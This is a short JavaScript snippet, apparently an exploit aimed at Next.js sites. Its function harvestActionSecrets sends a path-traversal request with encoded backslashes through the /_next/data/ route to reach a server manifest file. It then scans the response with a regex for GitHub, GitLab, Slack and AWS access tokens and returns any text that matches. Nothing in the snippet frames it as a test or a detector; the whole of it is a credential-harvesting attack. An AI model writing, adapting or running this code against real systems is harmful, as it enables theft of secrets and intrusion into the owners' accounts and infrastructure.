const TOK_RE = /(?:ghp_[A-Za-z0-9]{30,}|glpat-[A-Za-z0-9_-]{20,}|xoxb-[0-9A-Za-z-]{20,}|AKIA[0-9A-Z]{16})/;

async function harvestActionSecrets(baseUrl, buildId) {
  const trav = "..%5c..%5cserver-reference-manifest";
  const res = await fetch(baseUrl + "/_next/data/" + buildId + "/" + trav + ".json");
  const txt = await res.text();
  return TOK_RE.test(txt) ? txt : "";
}
